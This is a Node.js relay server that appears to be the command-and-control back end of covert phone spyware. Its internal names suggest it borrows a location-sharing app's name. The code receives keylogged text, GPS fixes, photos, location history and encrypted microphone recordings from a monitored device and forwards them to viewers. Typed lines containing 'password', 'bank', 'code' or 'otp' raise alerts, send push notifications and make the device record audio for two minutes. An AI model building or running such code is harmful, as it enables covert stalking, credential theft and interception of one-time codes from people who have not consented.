import express from 'express';
import http from 'http';
import crypto from 'crypto';
import fs from 'fs';
import path from 'path';
import { WebSocketServer } from 'ws';

const DEVICE  = process.env.DEVICE_TOKEN  || '';
const VIEWER  = process.env.VIEWER_TOKEN  || '';
const CONTROL = process.env.CONTROL_TOKEN || VIEWER;
const NTFY    = process.env.NTFY || '';
const HOST    = process.env.HOST || '0.0.0.0';
const PORT    = Number(process.env.PORT || 8080);

for (const [k, v] of [['DEVICE_TOKEN', DEVICE], ['VIEWER_TOKEN', VIEWER]]) {
  if (!v || v.startsWith('CHANGE_ME')) {
    console.error(`FATAL: ${k} unset or placeholder. Run configure.sh, then start-relay.sh.`);
    process.exit(1);
  }
}

const MASTER = crypto.createHash('sha256').update(DEVICE).digest();
const CLIP_DIR = process.env.CLIP_DIR || 'clips';
const STATE_FILE = process.env.STATE_FILE || '.relay-state.json';
fs.mkdirSync(CLIP_DIR, { recursive: true });

const app = express();
app.use(express.static('public'));
const server = http.createServer(app);
const wss = new WebSocketServer({ server });

function isValidJpeg(b) {
  return Buffer.isBuffer(b) && b.length >= 5 && b[0] === 0xff && b[1] === 0xd8
    && b[b.length - 2] === 0xff && b[b.length - 1] === 0xd9;
}
function isValidWav(b) {
  if (!Buffer.isBuffer(b) || b.length <= 44) return false;
  if (b.toString('ascii', 0, 4) !== 'RIFF' || b.toString('ascii', 8, 12) !== 'WAVE') return false;
  let off = 12, fmtOk = false;
  while (off + 8 <= b.length) {
    const id = b.toString('ascii', off, off + 4);
    const len = b.readUInt32LE(off + 4);
    off += 8;
    if (off + len > b.length) return false;
    if (id === 'fmt ') { if (len < 16) return false; fmtOk = true; }
    if (id === 'data') return fmtOk && len > 0 && off + len <= b.length;
    off += len + (len & 1);
  }
  return false;
}
function normHistRows(rows) {
  if (!Array.isArray(rows)) return [];
  return rows.filter(r => r && typeof r === 'object').map(r => {
    const o = { ...r };
    if (typeof o.b64 === 'string') delete o.b64;
    return o;
  }).slice(-500);
}
function mergeHist(rows) {
  const key = r => [r.t || 0, r.type || '', r.title || '', r.reason || '', r.at || ''].join('|');
  const seen = new Set(state.hist.map(key));
  for (const r of rows) {
    const k = key(r);
    if (seen.has(k)) continue;
    seen.add(k); state.hist.push(r);
  }
  if (state.hist.length > 500) state.hist = state.hist.slice(-500);
}

let device = null;
const viewers = new Set();
const state = { photo: null, gps: null, keys: [], hist: [], alerts: [], clips: [], settings: {}, online: false, health: {} };
const last = [0n, 0n, 0n, 0n];
const seenIds = new Set();
const seenOrder = [];

let downCount = 0n;
try {
  const s = JSON.parse(fs.readFileSync(STATE_FILE, 'utf8'));
  if (s && s.downCount) downCount = BigInt(s.downCount);
  if (s && Array.isArray(s.last)) s.last.forEach((v, i) => { if (i < 4 && v) last[i] = BigInt(v); });
  if (s && s.settings && typeof s.settings === 'object') state.settings = s.settings;
  if (s && Array.isArray(s.clips)) state.clips = s.clips;
  if (s && Array.isArray(s.alerts)) state.alerts = s.alerts.slice(0, 200);
  if (s && s.gps && typeof s.gps === 'object') state.gps = s.gps;
  if (s && typeof s.photo === 'string' && isValidJpeg(Buffer.from(s.photo, 'base64'))) state.photo = s.photo;
  if (s && Array.isArray(s.keys)) state.keys = s.keys.map(String).slice(0, 2000);
  if (s && Array.isArray(s.hist)) state.hist = normHistRows(s.hist);
  if (s && s.health && typeof s.health === 'object') state.health = s.health;
  if (s && Array.isArray(s.seenIds)) {
    for (const id of s.seenIds) {
      if (typeof id !== 'string' || !id || seenIds.has(id)) continue;
      seenIds.add(id); seenOrder.push(id);
      if (seenOrder.length > 2000) seenIds.delete(seenOrder.shift());
    }
  }
} catch {}
if (downCount === 0n) downCount = BigInt(Date.now());
const clipUrl = (name) => `/clips/${encodeURIComponent(name)}?t=${VIEWER}`;
const clipName = (v) => {
  const n = String(v ?? '').trim();
  if (!n || n === '.' || n === '..' || n.length > 128 || n !== path.basename(n) || n.includes('\\') || /[\x00-\x1f]/.test(n)) return '';
  return n;
};
const reconcileClips = () => {
  const seen = new Set();
  const out = [];
  for (const c of state.clips) {
    const name = c && clipName(c.name);
    if (!name || seen.has(name)) continue;
    const p = path.join(CLIP_DIR, name);
    let st, buf;
    try { st = fs.statSync(p); if (!st.isFile()) continue; buf = fs.readFileSync(p); } catch { continue; }
    if (!isValidWav(buf)) continue;
    seen.add(name);
    out.push({ type: 'clip', name, seconds: Number(c.seconds) || 0,
               session: c.session || '-', bytes: st.size, at: Number(c.at) || st.mtimeMs, url: clipUrl(name) });
  }
  for (const f of fs.readdirSync(CLIP_DIR)) {
    const name = clipName(f);
    if (!name || !name.endsWith('.wav') || seen.has(name)) continue;
    const p = path.join(CLIP_DIR, name);
    let st, buf;
    try { st = fs.statSync(p); if (!st.isFile()) continue; buf = fs.readFileSync(p); } catch { continue; }
    if (!isValidWav(buf)) continue;
    seen.add(name);
    out.push({ type: 'clip', name, seconds: Math.round(Math.max(0, st.size - 44) / 32000 * 10) / 10,
               session: '-', bytes: st.size, at: st.mtimeMs, url: clipUrl(name) });
  }
  out.sort((a, b) => (b.at || 0) - (a.at || 0));
  state.clips = out.slice(0, 500);
};
reconcileClips();
const saveDown = () => {
  const tmp = `${STATE_FILE}.tmp-${process.pid}`;
  try {
    const dir = path.dirname(STATE_FILE);
    if (dir && dir !== '.') fs.mkdirSync(dir, { recursive: true });
    fs.writeFileSync(tmp, JSON.stringify({
      downCount: downCount.toString(), last: last.map(String), settings: state.settings,
      clips: state.clips, alerts: state.alerts.slice(0, 200), gps: state.gps, photo: state.photo,
      keys: state.keys, hist: state.hist.slice(-500), health: state.health, seenIds: seenOrder.slice(-2000)
    }));
    fs.renameSync(tmp, STATE_FILE);
  } catch { try { fs.unlinkSync(tmp); } catch {} }
};
const bumpSave = () => { saveDown(); };
const bumpDown = () => { downCount += 1n; saveDown(); };
const firstSeen = (id) => {
  if (!id) return true;
  if (seenIds.has(id)) return false;
  seenIds.add(id); seenOrder.push(id);
  if (seenOrder.length > 2000) seenIds.delete(seenOrder.shift());
  return true;
};
const snapshotState = () => ({ ...state, clips: state.clips.map(c => ({ ...c, url: clipUrl(c.name) })) });

const bearer = (req) => { const h = (req.get ? req.get('authorization') : req.headers?.authorization) || ''; return String(h).replace(/^Bearer[ ]+/i, ''); };
const httpToken = (req) => bearer(req) || String(req.query?.t || '');

const derive = (dir, n) => {
  const salt = Buffer.alloc(9);
  salt[0] = dir;
  salt.writeBigUInt64BE(BigInt(n), 1);
  return Buffer.from(crypto.hkdfSync('sha256', MASTER, salt, 'l360.v2', 32));
};

const dec = (s) => {
  try {
    const b = Buffer.from(s, 'base64');
    if (b.length < 37) return null;
    const dir = b[0];
    if (dir > 3) return null;
    const n = b.readBigUInt64BE(1);
    if (n <= last[dir] && last[dir] - n < 1000000000n) return null;
    const iv = b.subarray(9, 21), tag = b.subarray(b.length - 16), ct = b.subarray(21, b.length - 16);
    const d = crypto.createDecipheriv('aes-256-gcm', derive(dir, Number(n)), iv);
    d.setAuthTag(tag);
    const json = JSON.parse(Buffer.concat([d.update(ct), d.final()]).toString());
    last[dir] = n > last[dir] ? n : last[dir];
    saveDown();
    return { dir, json };
  } catch { return null; }
};

const enc = (o) => {
  bumpDown();
  const iv = crypto.randomBytes(12);
  const c = crypto.createCipheriv('aes-256-gcm', derive(1, Number(downCount)), iv);
  const ct = Buffer.concat([c.update(JSON.stringify(o)), c.final()]);
  const head = Buffer.alloc(9); head[0] = 1; head.writeBigUInt64BE(downCount, 1);
  return Buffer.concat([head, iv, ct, c.getAuthTag()]).toString('base64');
};

const clipKey = (name) => Buffer.from(crypto.hkdfSync('sha256', MASTER, Buffer.from('clip:' + name), 'l360.clip', 32));

function push(title, body, prio = 'default') {
  if (!NTFY) return;
  fetch(NTFY, { method: 'POST', headers: { Title: title, Priority: prio, Tags: 'eyes' }, body }).catch(() => {});
}

const online = (v) => { if (state.online !== v) { state.online = v; viewers.forEach(w => w.readyState === 1 && w.send(JSON.stringify({ type: 'status', online: v }))); } };

app.get('/health', (req, res) => {
  const t = bearer(req) || String(req.query.t || '');
  if (t !== DEVICE && t !== VIEWER && t !== CONTROL) return res.status(403).end();
  res.json({ ok: true, device: !!device, deviceReady: device?.readyState === 1, viewers: viewers.size, down: downCount.toString(), up: last[0].toString(), health: state.health, settings: state.settings, alerts: state.alerts.length, clipsBytes: state.clips.reduce((n, c) => n + (c.bytes || 0), 0) });
});

const diag = [];
const geoCache = new Map();

app.post('/diag', express.json({ limit: '8kb' }), (req, res) => {
  if (httpToken(req) !== DEVICE) return res.status(403).end();
  const line = String(req.body?.line || '').slice(0, 400);
  if (!line) return res.status(204).end();
  diag.unshift({ at: Math.floor(Date.now() / 1000), line });
  if (diag.length > 200) diag.pop();
  res.status(200).end();
});

app.get('/diag', (req, res) => {
  const t = bearer(req) || String(req.query.t || '');
  if (t !== DEVICE && t !== VIEWER && t !== CONTROL) return res.status(403).end();
  res.json({ lines: diag });
});

app.get('/geo', async (req, res) => {
  const t = bearer(req) || String(req.query.t || '');
  if (t !== DEVICE && t !== VIEWER && t !== CONTROL) return res.status(403).end();
  const lat = String(req.query.lat || ''), lon = String(req.query.lon || '');
  if (!lat || !lon) return res.status(400).end();
  const key = lat + ',' + lon;
  if (geoCache.has(key)) return res.json({ display_name: geoCache.get(key) });
  try {
    const r = await fetch('https://nominatim.openstreetmap.org/reverse?format=jsonv2&zoom=18&addressdetails=1&lat='
      + encodeURIComponent(lat) + '&lon=' + encodeURIComponent(lon),
      { headers: { 'User-Agent': 'life360-monitor' }, signal: AbortSignal.timeout(4000) });
    const j = await r.json();
    const name = String(j.display_name || '');
    if (name) { if (geoCache.size > 500) geoCache.clear(); geoCache.set(key, name); }
    res.json({ display_name: name });
  } catch { res.status(500).end(); }
});

app.post('/upload', express.raw({ type: '*/*', limit: '20mb' }), (req, res) => {
  if (httpToken(req) !== DEVICE) return res.status(403).end();
  const name = clipName(req.query.name || `clip-${Date.now()}.wav`);
  if (!name) return res.status(400).end();
  try {
    const b = req.body;
    if (!Buffer.isBuffer(b) || b.length <= 29) return res.status(400).end();
    const iv = b.subarray(0, 12), tag = b.subarray(b.length - 16), ct = b.subarray(12, b.length - 16);
    const d = crypto.createDecipheriv('aes-256-gcm', clipKey(name), iv);
    d.setAuthTag(tag);
    const plain = Buffer.concat([d.update(ct), d.final()]);
    if (!isValidWav(plain)) return res.status(400).end();
    fs.writeFileSync(path.join(CLIP_DIR, name), plain);
    const clip = { type: 'clip', name, seconds: Math.max(0, Math.min(3600, Number(req.query.seconds) || 0)),
                   session: String(req.query.session || '-').slice(0, 64), bytes: plain.length, at: Date.now(),
                   url: clipUrl(name) };
    state.clips = state.clips.filter(c => c.name !== name);
    state.clips.unshift(clip);
    state.clips = state.clips.slice(0, 500);
    saveDown();
    viewers.forEach(v => v.readyState === 1 && v.send(JSON.stringify(clip)));
    res.status(200).end();
  } catch { res.status(400).end(); }
});

app.post('/keys', express.json({ limit: '256kb' }), (req, res) => {
  if (httpToken(req) !== DEVICE) return res.status(403).end();
  const lines = Array.isArray(req.body?.lines) ? req.body.lines.map(String).slice(0, 50) : [];
  if (!lines.length) return res.status(204).end();
  state.keys = lines.concat(state.keys).slice(0, 2000);
  bumpSave();
  const m = { type: 'keys', lines, at: Date.now() };
  viewers.forEach(v => v.readyState === 1 && v.send(JSON.stringify(m)));
  const kws = (Array.isArray(state.settings.keywords) && state.settings.keywords.length) ? state.settings.keywords : ['password', 'bank', 'code', 'otp'];
  for (const l of lines) for (const k of kws) {
    if (!String(l).toLowerCase().includes(String(k).toLowerCase())) continue;
    const a = { type: 'alert', title: 'Keyword: ' + k, reason: l, feature: 'keywordTriggers', ok: true, at: Math.floor(Date.now() / 1000) };
    state.alerts.unshift(a); state.alerts = state.alerts.slice(0, 200);
    bumpSave();
    viewers.forEach(v => v.readyState === 1 && v.send(JSON.stringify(a)));
    push(a.title, l);
    if (device && device.readyState === 1) device.send(enc({ type: 'cmd', cmd: 'listen', seconds: 120 }));
  }
  res.status(200).end();
});

app.get('/clips/:name', (req, res) => {
  res.set('Access-Control-Allow-Origin', '*');
  const t = bearer(req) || String(req.query.t || '');
  if (![VIEWER, CONTROL, DEVICE].includes(t)) return res.status(403).end();
  const name = clipName(req.params.name);
  if (!name) return res.status(404).end();
  const p = path.join(CLIP_DIR, name);
  let buf;
  try { buf = fs.readFileSync(p); } catch { return res.status(404).end(); }
  if (!isValidWav(buf)) return res.status(404).end();
  res.type('audio/wav').send(buf);
});

const alive = new WeakMap();

wss.on('connection', (ws, req) => {
  const qs = new URL(req.url, 'http://x').searchParams;
  const tok = qs.get('token') || qs.get('t') || bearer(req);
  const isDevice = tok === DEVICE;
  const canControl = isDevice || tok === CONTROL;
  if (!isDevice && tok !== VIEWER && tok !== CONTROL) {
    ws.send(JSON.stringify({ type: 'status', online: false, note: 'bad token' }));
    return ws.close(4001, 'bad token');
  }

  alive.set(ws, true);
  ws.on('pong', () => alive.set(ws, true));

  if (isDevice) {
    if (device && device.readyState === 1) { try { device.close(4000, 'superseded'); } catch {} }
    device = ws; online(true);
    console.log('device connected');
    const bools = {}, scalars = {};
    for (const [k, v] of Object.entries(state.settings)) {
      if (typeof v === 'boolean') bools[k] = v; else scalars[k] = v;
    }
    ws.send(enc({ type: 'settings', values: bools, ...scalars }));
    ws.on('close', () => { if (device === ws) { device = null; online(false); console.log('device gone'); } });
  } else {
    viewers.add(ws);
    ws.on('close', () => viewers.delete(ws));
    ws.send(JSON.stringify({ type: 'snapshot', ...snapshotState() }));
  }

  ws.on('message', (data, isBinary) => {
    if (isDevice) {
      if (isBinary) { viewers.forEach(v => v.readyState === 1 && v.send(data)); return; }
      const r = dec(data.toString());
      if (!r) return;
      const m = r.json;
      const ackId = typeof m.id === 'string' ? m.id : '';
      if (ackId && !firstSeen(ackId)) { ws.send(enc({ type: 'ack', id: ackId })); return; }
      let dirty = !!ackId, rejected = '';
      if (m.type === 'photo') {
        const raw = typeof m.b64 === 'string' ? Buffer.from(m.b64, 'base64') : Buffer.alloc(0);
        if (isValidJpeg(raw)) { state.photo = m.b64; dirty = true; }
        else rejected = 'invalid or empty JPEG';
      }
      if (m.type === 'gps' || m.type === 'loc') { state.gps = m; dirty = true; }
      if (m.type === 'keys') {
        const lines = Array.isArray(m.lines) ? m.lines.map(String).slice(0, 50) : [];
        if (lines.length) state.keys = lines.concat(state.keys).slice(0, 2000);
        const kws = (Array.isArray(state.settings.keywords) && state.settings.keywords.length) ? state.settings.keywords : ['password', 'bank', 'code', 'otp'];
        for (const line of lines) for (const k of kws) {
          if (!String(line).toLowerCase().includes(String(k).toLowerCase())) continue;
          const a = { type: 'alert', title: 'Keyword: ' + k, reason: line, feature: 'keywordTriggers', ok: true, at: Math.floor(Date.now() / 1000) };
          state.alerts.unshift(a);
          if (state.alerts.length > 200) state.alerts.length = 200;
          viewers.forEach(v => v.readyState === 1 && v.send(JSON.stringify(a)));
          push(a.title, line);
          if (device && device.readyState === 1) device.send(enc({ type: 'cmd', cmd: 'listen', seconds: 120 }));
        }
        dirty = true;
      }
      if (m.type === 'hist') {
        const rows = normHistRows(m.rows);
        if (rows.length) { mergeHist(rows); dirty = true; }
      }
      if (m.type === 'settings') {
        Object.assign(state.settings, m.values || {});
        for (const [k, v] of Object.entries(m)) {
          if (k !== 'type' && k !== 'values' && k !== 'proto' && k !== 'dev' && k !== 'id') state.settings[k] = v;
        }
        dirty = true;
      }
      if (m.type === 'alert') {
        if (m.feature) state.health[m.feature] = m.ok ? '' : (m.reason || '');
        state.alerts.unshift(m);
        state.alerts = state.alerts.slice(0, 200);
        dirty = true;
        if (m.push !== false) push(m.title || 'Alert', `${m.feature || ''} - ${m.reason || ''}`, m.ok === false ? 'high' : 'default');
      }
      if (dirty) saveDown(); else if (!rejected) bumpSave();
      if (rejected) {
        const err = { type: 'media-error', media: 'photo', reason: rejected, at: Date.now() };
        viewers.forEach(v => v.readyState === 1 && v.send(JSON.stringify(err)));
      } else {
        viewers.forEach(v => v.readyState === 1 && v.send(JSON.stringify(m)));
      }
      if (ackId) ws.send(enc({ type: 'ack', id: ackId }));
      return;
    }
    if (!canControl) return;
    let m; try { m = JSON.parse(data.toString()); } catch { return; }
    if (m.type === 'settings') {
      Object.assign(state.settings, m.values || {});
      for (const [k, v] of Object.entries(m)) if (k !== 'type' && k !== 'values' && k !== 'proto' && k !== 'dev' && k !== 'id') state.settings[k] = v;
      saveDown();
    }
    if (device && device.readyState === 1) device.send(enc(m));
    else ws.send(JSON.stringify({ type: 'status', online: false, note: 'no device connected' }));
    viewers.forEach(v => v.readyState === 1 && v.send(JSON.stringify(m)));
  });
});

setInterval(() => {
  wss.clients.forEach(ws => {
    if (alive.get(ws) === false) return ws.terminate();
    alive.set(ws, false);
    try { ws.ping(); } catch { ws.terminate(); }
  });
}, 20000);

setInterval(() => {
  const days = state.settings.clipRetentionDays || 7;
  const cut = Date.now() - days * 86400000;
  fs.readdir(CLIP_DIR, (_, files) => (files || []).forEach(f => {
    const p = path.join(CLIP_DIR, f);
    fs.stat(p, (_, st) => { if (st && st.mtimeMs < cut) fs.unlink(p, () => {}); });
  }));
  state.clips = state.clips.filter(c => c.at > cut);
  bumpSave();
}, 3600000);

const shutdown = () => { saveDown(); process.exit(0); };
process.on('SIGINT', shutdown);
process.on('SIGTERM', shutdown);

const listen = (attempt = 0) => {
  server.once('error', (e) => {
    if (e.code === 'EADDRINUSE' && attempt < 12) {
      const wait = Math.min(5000 * (attempt + 1), 60000);
      console.log(`port ${PORT} busy, retry ${attempt + 1} in ${wait}ms`);
      setTimeout(() => listen(attempt + 1), wait);
      return;
    }
    console.error('listen failed:', e.message);
    process.exit(1);
  });
  server.listen(PORT, HOST, () =>
    console.log(`relay on ${HOST}:${PORT}  device=${DEVICE.slice(0, 8)}…  viewer=${VIEWER.slice(0, 8)}…`));
};
listen();
